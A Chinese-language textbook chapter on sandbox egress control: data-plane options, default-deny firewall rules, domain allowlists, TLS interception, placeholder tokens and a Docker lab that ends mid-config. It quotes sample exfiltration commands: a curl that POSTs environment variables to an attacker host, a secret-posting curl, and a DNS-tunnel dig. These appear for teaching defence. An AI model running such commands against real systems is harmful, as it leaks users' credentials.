# 第 15 章 网络隔离、出站控制与零信任代理

> **本章学习目标**：
> - 理解"出站即边界"：为什么网络出站一开，前面几章的文件、进程、系统调用隔离就全部降级为"延迟泄漏"；
> - 掌握沙箱网络数据面的三层选择——内核虚拟设备（veth/TAP/bridge）、用户态栈（slirp4netns/pasta）、eBPF 拦截（XDP/TC），并能为 Rootless 与多租户场景选型；
> - 能够为沙箱搭建"默认拒绝 + 域名白名单 + 出口代理"的出站治理栈，并识破直连 IP、DNS 隧道等绕过手法；
> - 会用占位符令牌（Placeholder Token）架构把真实密钥从沙箱可达范围内彻底移除。

## 15.0 开篇：一条出站连接，一笔全量泄漏

2021 年 4 月，代码覆盖率服务商 Codecov 发现自家 Bash Uploader 脚本被篡改（事件详见 15.6 节复盘）。攻击者插入的载荷只有一行：

```text
curl -sm 0.5 -d "$(git remote -v)<<<<<< ENV $(env)" https://攻击者IP/upload/v2
```

它做的事情简单到残忍：把进程的全部环境变量 `env` POST 出去。彼时全球数以万计的 CI 流水线里，这个脚本在容器内运行——有 `seccomp`、有非 root 用户、有只读根文件系统，隔离不可谓不薄。但环境变量里有 AWS 密钥、GitHub Token、私有 registry 密码，而容器的出站网络是全开的。一条 curl，几秒钟，凭证就在了攻击者的机器上。事后 Codecov 官方报告的补救措施里排在最前面的，恰恰不是"加强沙箱"，而是通知客户轮换密钥、并在 CI 网络层收紧出站。

这个事件不是孤例，而是云时代的常态。往云上想：实例元数据服务（Instance Metadata Service, IMDS）地址 `169.254.169.254` 是一个链路本地地址，任何能访问它的进程都能换取该机器的云 IAM 临时凭证——2019 年 Capital One 的 1.06 亿条客户数据泄漏，起点正是一个服务端请求伪造（Server-Side Request Forgery, SSRF）打到了 IMDS（一句话概括，机制在第 2 章攻击面分层中已有定位）。沙箱场景里同理：Agent 执行的不可信代码哪怕被关在 gVisor 或 Firecracker 里，只要它能向 `169.254.169.254` 发一个 HTTP 请求，沙箱内"读不到宿主机文件"这件事就变得毫无意义——它直接从内核提供的"合法接口"领走了整台云主机的权限。

本章的根本矛盾由此展开：**隔离机制限制的是"沙箱能触达什么资源"，而出站网络是一个不鉴权、不审计、带宽充足的全局资源出口**。只要这个口子开着，前面章节里所有精心收窄的攻击面（文件系统、系统调用、设备）读到的东西——源码、密钥、私有数据——都会在几分钟内飞出去。我们要做三件事：把数据面收拢（15.2），把策略面立起来（15.3），把凭证从沙箱可达范围内物理移除（15.4）。

## 15.1 出站即边界：数据外泄的三条通道

先把威胁模型钉死。沙箱内的攻击者（被漏洞利用的代码、被间接提示词注入劫持的 Agent 工具调用，见第 2 章）手里有两个能力的**组合**：任意文件/内存读取 + 任意出站网络。单独任何一个都不致命，组合起来就是完整的数据外泄（Data Exfiltration）原语。外泄通道也不止 HTTP 一条：

| 通道 | 典型手法 | 带宽 | 检测难度 | 收口手段 |
| --- | --- | --- | --- | --- |
| HTTP/HTTPS POST | `curl -d "$SECRET" https://attacker/collect` | 最高，GB 级 | 中：目标域名/目的 IP 可策略化 | 默认拒绝 + 域名白名单 + 代理 |
| DNS 隧道 | `dig TXT $(base64 $SECRET).t.attacker.com`，数据编码进查询名 | 低（每查询约 30–200 B），可慢速积累 | 高：UDP/53 常被无条件放行 | 白名单解析器（本章 Lab）；否则查长度/熵 |
| 时间与大小隐蔽信道（Covert Channel） | 与白名单内合法对端（如模型 API）维持长连接，用请求节奏/包大小调制比特 | 极低（每秒几 bit） | 最高：流量本身"合法" | 无法靠过滤根除；靠凭证零暴露让读到的东西不值钱 |

三条通道带宽递减、检测难度递增，这正是纵深防御（Defense-in-Depth）的理由：白名单掐死第一条，DNS 白名单解析器掐死第二条，而第三条决定了**即便网络被彻底收口，凭证也不能进沙箱**——这是 15.4 节的全部动机。

另一个必须纠正的心智偏差：出站不等于"访问互联网"。出站的目的地集合里还包括：

- **IMDS**（`169.254.169.254` / IPv6 `fd00:ec2::254`）：AWS IMDSv2 要求先 `PUT` 换取 token，并把默认跳数（hop limit）设为 1，使经 NAT 转发的容器请求被 TTL 递减机制天然拒绝；但共享宿主机网络命名空间的进程（hostNetwork 沙箱）仍然可达。GCP 则强制要求 `Metadata-Flavor: Google` 请求头。**结论：不能依赖云厂商默认值，沙箱网段到链路本地段必须显式 DROP**（15.3 节规则示例）。
- **VPC 内网服务**：无认证的 Redis、Kubernetes API、其他租户的沙箱、服务网格的控制端口——横向移动（Lateral Movement）的每一步都以"出站"为形式。
- **沙箱彼此**：多租户平台上，租户 A 的沙箱扫描到租户 B 的沙箱，同样是隔离失败。CNI 的 per-namespace 策略与 15.2 节的 veth 拓扑决定了这种流量是否存在。

一句话总结本节：**默认拒绝是前提，白名单是能力，凭证不落地是兜底**。下面按数据面、策略面、凭证面逐层展开。

## 15.2 沙箱网络数据面：从 veth 到 eBPF

### 15.2.1 内核虚拟设备基石

**veth 对（virtual ethernet pair）**是容器网络的最小原语。`ip link add veth0 type veth peer name veth1` 创建两个互相直连的虚拟网卡；把 `veth1` 用 `ip link set veth1 netns $PID` 塞进沙箱改名 `eth0`，`veth0` 留在宿主机侧接进网桥——这就是 Docker/runc 默认网络的全部真相（容器侧组装见第 6 章，此处只讲设备本身）。值得记住的三个机制细节：

1. **发送即接收**。veth 驱动的 `xmit` 不走任何"线"，而是直接把 skb 排入对端的 NAPI 接收队列，全程在宿主机内存里完成。因此"veth 丢包"永远只有一个原因：对端 down 或队列溢出——排查容器网络不通，第一件事是 `ip -d link show` 看两端的状态与 MAC 是否还在（MAC 随机生成，可用 `ip link set dev veth0 address 02:42:ac:11:00:02` 固定，方便网桥 FDB 与策略定位）。
2. **捕获不改道**。要镜像沙箱全部流量做审计而完全不影响转发，在 veth 主机端挂 ingress qdisc，用 `mirred` 动作复制一份到 TAP：

```bash
# 目标内核：Linux 5.15+；需要 root（CAP_NET_ADMIN）
set -euo pipefail
ip tuntap add dev tap-mirror mode tap          # 供宿主机侧 tcpdump/IDS 打开
tc qdisc add dev veth0 ingress
# 无条件匹配（u32 match u32 0 0）：把经过 veth0 入方向的每个帧镜像一份给 tap-mirror
tc filter add dev veth0 parent ffff: protocol all u32 match u32 0 0 \
  action mirred egress mirror dev tap-mirror
```

3. **TUN 与 TAP 的差别在协议层**。`/dev/net/tun` 设备用 `TUNSETIFF` 创建：`IFF_TUN` 每次 `read()` 返回一个裸 IP 包（L3），`IFF_TAP` 返回完整以太网帧（L2，因此能进网桥）。gVisor 的 netstack（第 7 章）与 Firecracker 的 virtio-net 后端（第 9 章）都建立在这对接口上。fd 可以由特权 helper 创建后经 Unix 域 socket 传给无特权进程——Android `VpnService` 与 Chromium 网络沙箱就是这么做的。

```c
/* TUN/TAP 打开的最小实现。需要 CAP_NET_ADMIN，或接收已打开的 fd。 */
#include <fcntl.h>
#include <linux/if.h>
#include <linux/if_tun.h>
#include <stdio.h>
#include <string.h>
#include <sys/ioctl.h>
#include <unistd.h>

int tun_open(const char *name, short flags /* IFF_TUN 或 IFF_TAP */) {
    struct ifreq ifr;
    memset(&ifr, 0, sizeof(ifr));
    ifr.ifr_flags = flags | IFF_NO_PI;                 /* 不带额外协议头 */
    strncpy(ifr.ifr_name, name, IFNAMSIZ - 1);
    int fd = open("/dev/net/tun", O_RDWR);
    if (fd < 0) { perror("open /dev/net/tun"); return -1; }
    if (ioctl(fd, TUNSETIFF, &ifr) < 0) {              /* 此刻设备被绑定到调用者所在 netns */
        perror("ioctl TUNSETIFF"); close(fd); return -1;
    }
    return fd;  /* read() 收包，write() 注入包，语义与普通 socket fd 一致 */
}
```

**Linux Bridge 与 OVS** 的取舍是"简单 vs 表达力"。Bridge 就是一个内核 L2 交换机：MAC 学习、FDB 老化、VLAN 过滤，规则表达止步于 iptables 的 IP/端口五元组。OVS 增加 OpenFlow 多级流表、VXLAN/Geneve 隧道、原生镜像动作与（DPDK）用户态数据面，跨主机 overlay 与"给某沙箱单独接一条镜像"都是一条流表的事，代价是 ovsdb/ovs-vswitchd 两个守护进程与陡增的运维面。单机跑几十上百个沙箱的 Agent 平台，bridge 足够；跨节点多租户，OVS（或直接上 Cilium，见下文）才够用。

**Macvlan 的坑**必须单独说。Macvlan 让容器在物理网卡上直接派生自己的 MAC+VLAN，交换机眼里每个容器是一台独立主机，性能近乎直连。但它有两条内核层面的硬限制：第一，**macvlan 子接口与父接口（宿主机自身）之间不能直接通信**——内核在收包路径上禁止 macvlan 把帧交给父设备，这是 macvlan 设计里防止地址混乱的有意行为，不是 bug；宿主机要访问容器就得自己也挂一个 macvlan 子接口，而这样一来"宿主机管理面"又暴露进了容器广播域。要厘清这条只约束"父↔子"，**同父的兄弟子接口之间能否互通取决于 macvlan 模式**：Docker macvlan 驱动默认 `macvlan_mode=bridge`，bridge 模式允许同父子接口互相通信；只有 `private` 模式才禁止兄弟互通，`vepa` 模式把帧全部甩给上游交换机、能否回环取决于交换机是否支持 hairpin。第二，**无线网卡基本不可用**：802.11 要求每客户端单一 MAC，AP 会丢弃多 MAC 帧。Ipvlan 用共享父 MAC 绕开了交换机 MAC 表上限和 Wi-Fi 限制，代价是彻底失去 L2 层隔离。结论：沙箱网络里 macvlan 只适合"容器即虚拟机、与同网段宿主机老死不相往来"的托管场景。

**CNI（Container Network Interface）不是实现，是规范**：运行时把 `CNI_COMMAND=ADD`、`CNI_CONTAINERID`、`CNI_NETNS=/proc/<pid>/ns/net` 等环境变量交给一个插件二进制，插件负责建 veth/配 IP（IPAM 可以是内置、host-local 或 DHCP），返回结果 JSON。Kubernetes 的 NetworkPolicy 声明本身不产生任何数据面，真正落地的是所选 CNI 插件（Cilium/Calico……）的策略引擎。这个"声明与执行分离"的模型正好是 15.3 节策略面的部署形态。

### 15.2.2 无特权网络：slirp4netns、pasta、gvproxy

veth、bridge、TAP 全都要求 `CAP_NET_ADMIN`。Rootless 容器理论上可以在**自己拥有的用户命名空间（User Namespace）+ 网络命名空间**里获得这个能力（见第 3 章），但许多发行版默认收紧非特权 user namespace，且 userns 内网桥的邻居发现、端口转发都要重做。于是出现了"把整栈搬到用户态"的三代方案：

- **slirp4netns**：经典 SLIRP 用户态 TCP/IP 栈。它以 `setns(/proc/<沙箱pid>/ns/net, ...)` 进入目标网络命名空间，在里面开 TAP，把容器发出的 TCP/UDP/ICMP **逐包解析后翻译成宿主机上的真实 socket 调用**，内置 DHCP/DNS，另开一个 API socket 供运行时动态加端口转发。Rootless Podman 长期以此为默认。缺点：用户态实现完整协议状态机，单线程逐包处理，吞吐与延迟都输内核栈一个量级。
- **pasta（passt）**：Red Hat 主导，思路是反过来的——**根本不搬运数据包，直接"翻译命名空间"**。pasta 在目标 netns 内开 TAP，但只解析帧的 L2/L3/L4 头部，把每条连接映射成宿主机上一个真实 socket（端口区间做无状态映射），数据本体交给宿主机内核协议栈，全程没有用户态 TCP 状态机、没有逐包数据拷贝；它是一个单进程、无外部依赖、体量相对紧凑的 C 程序，因而易于审计。Podman 自 5.0 起已把 Rootless 默认后端换成 pasta。
- **gvproxy**：虚拟机形态（Podman Machine / Podman Desktop）下的"用户态交换机"，用 gVisor netstack（第 7 章）在宿主机进程里实现路由器，经 vsock/virtio 与 Guest 相连，内置 DHCP/DNS 与 HTTP 配置 API。它证明了一件事：gVisor 的 netstack 可以脱离 gVisor 单独当网络组件复用。

| 方案 | 特权需求 | 原理 | 吞吐 | 典型使用方 |
| --- | --- | --- | --- | --- |
| veth + bridge | `CAP_NET_ADMIN` | 内核设备直连 | 内核级 | Docker/runc 默认 |
| slirp4netns | 无（纯用户态） | 用户态栈逐包转发 | 低 | Rootless Podman（旧默认） |
| pasta | 无（纯用户态） | 头翻译 → 宿主机 socket | 接近内核 | Rootless Podman 5.0+ 默认 |
| gvproxy | 宿主机进程级 | gVisor netstack 虚拟路由 | 中 | Podman Machine |

### 15.2.3 eBPF/XDP 拦截：策略执行点该放在哪

先给铁律：**策略执行点必须在沙箱网络命名空间之外**。沙箱内的 iptables/nftables 需要 `NET_ADMIN` 才改得动，而一旦代码逃逸或拿到该能力，墙内之墙形同虚设——这与第 18 章"监控探针不能放在沙箱内部"是同一个论证。可用的挂载点从早到晚排成一列：

```mermaid
flowchart TD
  ETH0["eth0<br/>（沙箱 ns<br/>内端）"]
  subgraph HOST["宿主机网络<br/>命名空间"]
    ETH0 ---|"内核内直接入队<br/>不经任何'线'"| VE["veth 主机端"]
    VE --> BR["Linux Bridge<br/>/ OVS"]
    BR --> NF["nftables /<br/>iptables<br/>默认拒绝 +<br/>端口白名单"]
    VE -.->|"XDP：最早点<br/>仅能丢弃"| X["XDP_DROP<br/>DDoS/恶意 IP"]
    VE -->|"TC clsact<br/>eBPF + L3/L4"| TC["tc eBPF<br/>Cilium bpf_lxc"]
  end
```

（接上图）报文进入 Host 命名空间并经 veth 与网桥后，由 nftables 默认拒绝策略决定放行到 DNS 解析器、出口代理，或直接丢弃。

```mermaid
flowchart TD
  subgraph HOST["宿主机网络<br/>命名空间"]
    NF["nftables /<br/>iptables<br/>默认拒绝 +<br/>端口白名单"]
    NF -->|"仅放行 :53"| DNS["DNS 白名单<br/>解析器"]
    NF -->|"仅放行 8080/443"| PX["出口代理<br/>/ MITM"]
    NF -->|其余 DROP<br/>含<br/>169.254.169.254| KILL["丢弃"]
    PX --> WAN["外部 API"]
    DNS --> WAN
  end
```

- **XDP** 在驱动的 NAPI 轮询点运行，早于 `sk_buff` 分配：`XDP_DROP` 连 skb 都不创建，是小包洪泛场景的天花板，适合"已知恶意源/目的的直接早丢"。但 XDP 只存在于**入方向**，拿不到完整连接跟踪，也做不了 NAT——**出站策略不能靠 XDP**。
- **TC eBPF**：在 veth 两端挂 `clsact` qdisc，入/出方向都能执行 BPF 程序（`tc filter add dev veth0 egress bpf da obj policy.o sec to_network`），可读连接跟踪、可改包头、可 `bpf_redirect` 直接转发。Cilium 的数据面正是 tc：`bpf_lxc.o` 挂在每个 Pod 的 veth 上，把标签（label）编译成数字身份，用 BPF map 做 O(1) 的策略查找与有状态放行——相比 iptables 随规则数线性扫描，万级规则也不退化。这就是"沙箱出站白名单"在 Kubernetes 里的正统形态（NetworkPolicy 的 L3/L4 由 tc eBPF 执行）。
- **L7**：eBPF 不解析 HTTP，Cilium 的做法是用 sockmap/sk_msg 把匹配 L7 策略的 socket 重定向到每节点的 Envoy，由 Envoy 执行 HTTP/gRPC/Kafka 层的允许/拒绝/替换。**这一层与 15.3/15.4 节的出口代理是同一件事的两种部署形态**：Cilium 的 Envoy 与本章 Lab 里的 mitmproxy 扮演相同的"困惑的代理人（Confused Deputy）防线"角色——它认识真密钥，沙箱不认识。

## 15.3 出口治理：默认拒绝、域名白名单与 TLS 中间人

### 15.3.1 默认拒绝出站

策略层的第一块砖是一条"除代理与 DNS 外一律不通"的规则链。Docker 环境下官方建议的注入点是 `DOCKER-USER` 链（Docker 不覆盖它、容器重启不丢）：

```bash
#!/usr/bin/env bash
# 默认拒绝出站：沙箱网桥 br-sbx（172.30.0.0/24）除 DNS(.2) 与宿主机上的出口代理外一律不通
# 目标：Linux 5.15+，iptables-nft 后端；需要 root
set -euo pipefail
BR=br-sbx; DNS=172.30.0.2; PROXY_PORT=18080

# 1) 透明劫持：80/443 重定向到**宿主机上**的 mitmdump。这里用 REDIRECT 而不是 DNAT 到某个容器 IP，
#    因为透明代理要靠 SO_ORIGINAL_DST 向 conntrack 取回原始目的地址，而这条查询只在「执行 NAT 的那个
#    网络命名空间」里有效：NAT 记在宿主机、代理跑在另一个 netns 的容器里就取不到（15.5 Lab 把 redirect
#    装进代理容器自己的命名空间，是同一个道理的另一种部署形态）。
iptables -t nat -A PREROUTING -i "$BR" -p tcp --dport 80  -j REDIRECT --to-ports "$PROXY_PORT"
iptables -t nat -A PREROUTING -i "$BR" -p tcp --dport 443 -j REDIRECT --to-ports "$PROXY_PORT"

# 2) 出站白名单（插在 Docker 自有链之前，重启容器/守护进程不丢规则）
iptables -N SBX-EGRESS
iptables -A SBX-EGRESS -m conntrack --ctstate ESTABLISHED,RELATED -j ACCEPT
iptables -A SBX-EGRESS -i "$BR" -d "$DNS"   -p udp --dport 53   -j ACCEPT
# 被劫持的连接目的地已是宿主机自身：走 INPUT，不进 DOCKER-USER/FORWARD。
# 宿主机 INPUT 若是默认拒绝策略，需要为代理端口单独放行一条。
iptables -A INPUT -i "$BR" -p tcp --dport "$PROXY_PORT" -j ACCEPT
# 3) 显式拒绝云元数据与 RFC1918：IMDS 与内网横向移动物理断路
iptables -A SBX-EGRESS -i "$BR" -d 169.254.169.254/32 -j REJECT --reject-with icmp-host-prohibited
iptables -A SBX-EGRESS -i "$BR" -d 10.0.0.0/8     -j DROP
iptables -A SBX-EGRESS -i "$BR" -d 172.16.0.0/12  -j DROP
iptables -A SBX-EGRESS -i "$BR" -d 192.168.0.0/16 -j DROP
iptables -A SBX-EGRESS -i "$BR" -j DROP                            # 默认拒绝
iptables -I DOCKER-USER -i "$BR" -j SBX-EGRESS
```

nftables 原生写法（同一语义，适合非 Docker 的自建网桥——沙箱流量经宿主机**转发**，所以挂 `forward` 链；Lab 15.5 会看到它的 output-hook 变体被塞进沙箱命名空间自己执行）：

```nft
table inet sbx_egress {
  chain hijack {
    type nat hook prerouting priority dstnat; policy accept;
    # 80/443 全部 redirect 给宿主机上的代理（代理必须与这条 NAT 同命名空间，见上面的说明）
    iifname "br-sbx" meta l4proto tcp tcp dport { 80, 443 } redirect to :18080
  }
  chain fwd {
    type filter hook forward priority filter; policy drop;   # 默认拒绝转发
    iifname != "br-sbx" accept                               # 只治理沙箱网段进来的流量
    ct state established,related accept
    ip daddr 172.30.0.2  udp dport 53    accept
    # 被劫持的 80/443 目的地已是宿主机自身，走 input 链，不在这里放行
    ip daddr 169.254.0.0/16              reject   # IMDS 与全部链路本地
    ip daddr { 10.0.0.0/8, 172.16.0.0/12, 192.168.0.0/16 } reject
  }
}
```

注意 `REJECT` 与 `DROP` 的区别是有意为之：对 IMDS 返回明确的拒绝（让良性探测快速失败），对内网段静默丢弃（不给扫描者回声）。

### 15.3.2 域名白名单：DNS 合成 IP + 代理 SNI 校验

企业白名单要按**域名**表达，但内核只会按 IP 过滤，而 CDN 域名对应的 IP 天天变。工业标准架构是 DNS 与代理两处协作，缺一不可：

1. **DNS 代理只解析白名单**：命中 → 返回真实 IP，或返回一个**合成 IP**（如 `198.18.0.0/15` 基准测试段，反正代理不依赖这个地址）；未命中 → NXDOMAIN 或 sinkhole。DNS 成为第一道名单执行点。
2. **出口代理按名字二次放行**：代理拿到被劫持的连接后，用 TLS ClientHello 里的 SNI（HTTPS）或 `Host` 头（HTTP）恢复"用户想去哪"，再对白名单校验。这一步防住三种绕过：DNS rebinding（解析一次给白名单 IP、再改指攻击者 IP）、直连 IP 裸请求（见下）、以及程序自己写死 hosts 的旁路。Envoy 的 `filter_chain_match: server_names` 或 dynamic forward proxy、squid 的 SSL-Bump 模式、mitmproxy 的 addon，都能实现；**代理侧校验的必须是 SNI/Host，绝不能信任目的 IP**——IP 是 DNS 的副产品，随时可以不一致。

透明劫持（本节第 1 段代码的 REDIRECT）在这里变得不可或缺：**显式代理（`HTTPS_PROXY` 环境变量）会被攻击代码直接清掉**，只有网络层劫持让"忽略代理"等于"断网"。

### 15.3.3 TLS MITM：看见、改掉、也看得破

中间人（Man-in-the-Middle, MITM）代理让沙箱信任企业/平台自签根证书，从而能明文检视 HTTPS——这是 15.4 节凭证替换的执行基础，也是内容审计的来源。两个边界必须诚实写明：

- **证书固定（certificate pinning）绕过 MITM**：浏览器与不少移动 SDK 内置或缓存固定证书指纹（Computer-Use Agent 的沙箱里尤其常见，见第 11 章），MITM 证书会被客户端直接拒绝。策略上只能二选一：按 SNI 放行直通（passthrough，放弃七层可见性）或放弃该域名。
- **合规**：MITM 解密第三方流量在多数司法辖区需要对终端用户明示授权，平台内部自研 Agent 与对外开放产品边界不同，部署前过法务。

顺带一个前瞻：ECH（Encrypted Client Hello，加密客户端问候）会把 SNI 一并加密，届时"代理读 SNI"将退化，名称级 HTTPS 过滤的权威必须移回 DNS 侧（配合禁用 DoH 逃逸）或端到端能力授权。今天的主流部署仍建立在明文 SNI 上。

### 15.3.4 直连 IP 与 DNS 隧道：白名单的两条地道与两堵墙

攻击者不解析域名、直接 `curl https://203.0.113.9` 怎么办？DNS 重写完全失效。对策是"段封锁 + 名字策略"的组合：15.3.1 的链已把私网/链路本地物理切断；对公网 IP 段，透明劫持会把**一切** 80/443 拖进代理，而代理发现 `Host`/SNI 是个 IP 地址——不在域名名单——直接拒绝。换句话说：**DNS 白名单负责"便利地放行好的"，IP 段封锁与代理名字校验负责"确定性地拦住坏的"**，两者互为冗余。

DNS 隧道的检测同样分层。最优解仍是架构性消除：沙箱 DNS 只指向白名单解析器（`no-resolv`，永不转发），隧道因"对端收不到查询"而不成立。若业务必须保留转发，退而求其次做检测，维度就三条：

```python
# 示意：DNS 查询名异常粗筛（部署在 DNS 代理或 dnstap 消费端，非完整实现）
import math

def entropy(s: str) -> float:
    return -sum((c := s.count(ch)) / len(s) * math.log2(c / len(s)) for ch in set(s))

def suspect(qname: str) -> bool:
    first = qname.split(".", 1)[0]              # 最左标签
    if len(first) >= 30:                        # 隧道标签被拉满 63 字符上限
        return True
    if entropy(first) > 4.0 and len(first) >= 20:   # base32/base64 编码的高熵特征
        return True
    return False                                 # 另配合：查询速率 QPS、TXT/NULL 类型占比告警
```

检测只能降低隧道速率、制造告警，**白名单解析器才能杜绝它**——这是本节唯一需要背下来的结论。

## 15.4 凭证零暴露：占位符令牌架构

先看每天都在发生的反模式：

```python
# 反模式：把真实密钥作为环境变量注入沙箱（主线二意义上的环境权限）
run_sandbox(task_script, env={
    "OPENAI_API_KEY": os.environ["OPENAI_API_KEY"],  # 真实密钥，长期有效，全量权限
    "GITHUB_TOKEN":   repo_admin_token,              # 仓库管理员令牌
    "AWS_ACCESS_KEY_ID":     aws_key,
    "AWS_SECRET_ACCESS_KEY": aws_secret,
})
# 只要沙箱还能发出一条 HTTP 请求，上面四个值就都应视为已泄漏
```

为什么是"视为已泄漏"而不是"小心使用"：环境变量是**环境权限（Ambient Authority）**的教科书样本——它不区分读它的代码是谁、想干什么。沙箱内任何一行代码都可能读到它：间接提示词注入让 Agent 自己执行 `env`；一个第三方依赖偷偷上报构建环境；报错栈打印了 `os.environ`（15.6 节 Travis CI 事故正是日志路径）。防线如果建立在"沙箱里的代码不会去读 env"上，就仍然是一堵不设防的墙。

正确架构把两件事彻底拆开：**沙箱携带"身份的引用"，代理携带"权限的本体"**。流程如下：

```mermaid
sequenceDiagram
    autonumber
    participant C as 沙箱内代码
    participant D as DNS 白名单解析器
    participant P as 出口代理（沙箱外，独立身份）
    participant V as 密钥库 / STS
    participant A as api.openai.com
    C->>D: 解析 api.openai.com
    D-->>C: 合成/真实 IP（非白名单域名 → NXDOMAIN）
    C->>P: HTTPS 请求（透明劫持，绕不过）<br/>Authorization: Bearer sk-placeholder-xxx
    P->>P: 校验：SNI==Host ∈ 白名单？<br/>路径 ∈ {/v1/chat/completions}？<br/>沙箱身份与用途匹配？
    P->>V: 按"该沙箱 + 该用途"申请短期令牌
    V-->>P: 真密钥/STS 令牌（TTL 分钟级，带配额）
    P->>A: 替换 Authorization 头后转发
    A-->>P: 模型响应
    P-->>C: 响应原样返回<br/>（沙箱内任何代码从未见过真密钥）
```

要点逐条对应：

- **占位符令牌（Placeholder Token）**：沙箱环境变量里只有 `sk-placeholder-xxx` 这类无意义字符串。攻击者哪怕把 `env` 全量 POST 出去，泄漏的也只是一个常量。真实密钥存放在沙箱生命周期不可触及的进程/主机与密钥库（Vault/KMS）里，网络位置上由"沙箱只能到达代理"保证无从探测。
- **按域名+路径的能力粒度**：代理对每个沙箱只授权 `{api.openai.com: /v1/chat/completions}` 级别的组合，路径不匹配直接 403。这就是主线二在网络维度的落点——把"带着一串全权限字符串的 ambient token"换成"指向窄能力的句柄"：沙箱持有的是**可被代理审计和撤销的调用意图**，而非密钥本身。
- **短期化与限额**：代理现取的是分钟级 TTL 的 STS 令牌，附带每任务请求数/美元上限；泄漏代理侧被窃取的令牌也快速过期。
- **审计顺带白送**：代理日志天然构成"凭证使用日志"——哪个沙箱、何时、调了哪个路径，对接第 18 章的执行收据体系。

同样的哲学在其他隔离栈里早已存在：WASI 的 socket 能力必须由宿主机显式导入沙箱实例（见第 13 章），Firecracker 用 vsock 承担控制面从而数据面可以全拒（见第 9 章）。网络出站治理不是新增特例，而是"环境权限 → 能力"范式转移补上的最后一块拼图。

## 15.5 Lab：无密钥沙箱 + 可信出口代理原型

**环境要求**：Linux 宿主机（Ubuntu 24.04，内核含 `nf_tables`；Docker Engine 24+ 与 Compose v2）。全程不需要宿主机 root 之外的网络改造，两道闸门分别装在两个容器里：**默认拒绝**在沙箱自己的网络命名空间（`NET_ADMIN` 只给入口脚本用；沙箱内规则若随该能力一起暴露给不可信代码则不可依赖，生产部署应把同一条链移到宿主机网桥，由 `DOCKER-USER` 版本接管，见 15.3.1），**透明劫持**在代理容器的命名空间里——原因见下面 `proxy/gw.nft` 那段，一句话：策略执行点必须在沙箱之外。

拓扑：两个 `internal` Docker 网络（都无互联网出口）。服务网段 `172.30.0.0/24` 上有 mitmproxy 透明代理、占位上游（`httpbin`，冒充 api.openai.com）与"攻击者收集器"（`evil`，nginx）；沙箱与 DNS 白名单解析器单处 `172.31.0.0/24`，沙箱的默认网关指向代理容器在网内的第二块网卡。这样沙箱眼里除 DNS 外的所有地址都是"外面"，80/443 必须经代理转发，也就必然被它接管；而 `evil` 对沙箱依然可达（DNS 能解析、路由能通、端口开着），证明拦截来自策略而非物理断网。目录树：

```text
lab15/
├── docker-compose.yml
├── setup.sh / run_demo.sh
├── dns/      Dockerfile + dnsmasq.conf
├── proxy/    Dockerfile + gw.nft + gw-init.sh + policy.py
└── sandbox/  Dockerfile + egress.nft + egress-init.sh + leaky_job.sh
```

```yaml
# docker-compose.yml —— 沙箱能路由到“攻击者”，但 80/443 一律被代理接管：拦截来自策略而非断网
name: lab15
services:
  dns:                            # 白名单解析器与沙箱同网段：解析不必跨网段转发
    build: ./dns
    networks: { sbxin: { ipv4_address: 172.31.0.3 } }
  proxy:
    build: ./proxy
    cap_add: [NET_ADMIN]          # 入口脚本在**本**命名空间装 redirect：NAT 与 mitmproxy 必须同 netns
    sysctls: { net.ipv4.ip_forward: "1" }   # 它是沙箱的默认网关，转发的东西由自己的 forward 链裁决
    environment:
      # 真密钥只存在于代理进程环境；生产环境换成 Vault/KMS 现取现用
      UPSTREAM_OPENAI_KEY: "sk-REALSECRET-from-vault"
    volumes: [./ca:/home/mitmproxy/.mitmproxy]   # CA 持久化：重建容器不换根证书
    networks:                     # 两块网卡：服务网段 + 沙箱网段的唯一出口
      sbx:   { ipv4_address: 172.30.0.3 }
      sbxin: { ipv4_address: 172.31.0.2 }
  httpbin:                        # 占位上游，冒充 api.openai.com 的回显服务
    image: kennethreitz/httpbin
    networks: { sbx: { ipv4_address: 172.30.0.4 } }
  evil:                           # “攻击者收集器”：沙箱可路由可达，专门用来证明拦截来自策略
    image: nginx:1.27-alpine
    networks: { sbx: { ipv4_address: 172.30.0.5 } }
  sandbox:
    build: ./sandbox
    cap_add: [NET_ADMIN]          # 仅供启动脚本装默认拒绝链；真实平台中任务代码不应继承此容器
    environment:                  # 全部是占位符，没有一行真值
      OPENAI_API_KEY: "sk-placeholder-xxx"
      GITHUB_TOKEN: "ghp_placeholder-xxx"
    dns: [172.31.0.3]
    volumes: [./ca:/ca:ro]
    networks:
      sbxin:
        ipv4_address: 172.31.0.10
        ipv4_gateway: 172.31.0.2  # 默认网关=代理容器：沙箱视角下 80/443 全是“对外”流量
networks:
  sbx:
    internal: true                # Docker 层第一道闸：该网段没有互联网出口
    ipam: { config: [ { subnet: 172.30.0.0/24 } ] }
  sbxin:
    internal: true                # 沙箱网段同样没有互联网出口
    ipam: { config: [ { subnet: 172.31.0.0/24 } ] }
```

沙箱侧只留**默认拒绝**（`sandbox/egress.nft`）：只放 DNS 与 80/443，其余（ICMP、其它端口、内网地址）一律丢弃。80/443 之所以可以整体放行，是因为无论目的地是哪个地址，它们都会在下游被代理接管——清掉 `HTTPS_PROXY` 也绕不过：

```nft
table inet egress {
  chain out {
    type filter hook output priority filter; policy drop;   # 默认拒绝出站
    oifname "lo" accept
    ct state established,related accept
    ip daddr 172.31.0.3 udp dport 53       accept   # 仅白名单 DNS 解析器
    meta l4proto tcp tcp dport { 80, 443 } accept   # 80/443 交给网关上的代理接管
  }
}
```

**接管规则必须与代理同一个网络命名空间**（`proxy/gw.nft`）。mitmproxy 的透明模式用 `getsockopt(SO_ORIGINAL_DST)` 向 conntrack 询问「这条连接本来要去哪」，而这条查询只在**执行 NAT 的那个命名空间**里查得到答案。把 DNAT 写在沙箱 OUTPUT 链上，连接到达代理容器时目的地址已经变成 `172.30.0.3:8080`，代理自己的 netns 里没有对应的 NAT 记录，`SO_ORIGINAL_DST` 只能失败（mitmproxy 随即在日志里打出 `Transparent mode failure: ...` 并断开连接），恢复不出 `api.openai.com:443`，后面的 HTTPS 演示与 403 演示全都不成立。写进代理自己的 prerouting，配合「沙箱把代理当默认网关」，问题消失；顺带一个额外好处：策略执行点从此在沙箱之外，任务代码哪怕 `nft flush ruleset` 也拆不掉接管。装对没有，看 `docker compose logs proxy`：每条流程日志打印的目的地址就是 `SO_ORIGINAL_DST` 恢复出来的原始目的（`api.openai.com` 这次解析到的是 `172.30.0.4:443`），这是唯一凭据，别靠「看起来能通」下结论：

```nft
table inet gw {
  chain hijack {
    type nat hook prerouting priority dstnat; policy accept;
    # 只接管**转发进来**的 80/443；代理自己发起的上游连接走 output，不经 prerouting，不会成环
    iifname != "lo" meta l4proto tcp tcp dport { 80, 443 } redirect to :8080
  }
  chain fwd {
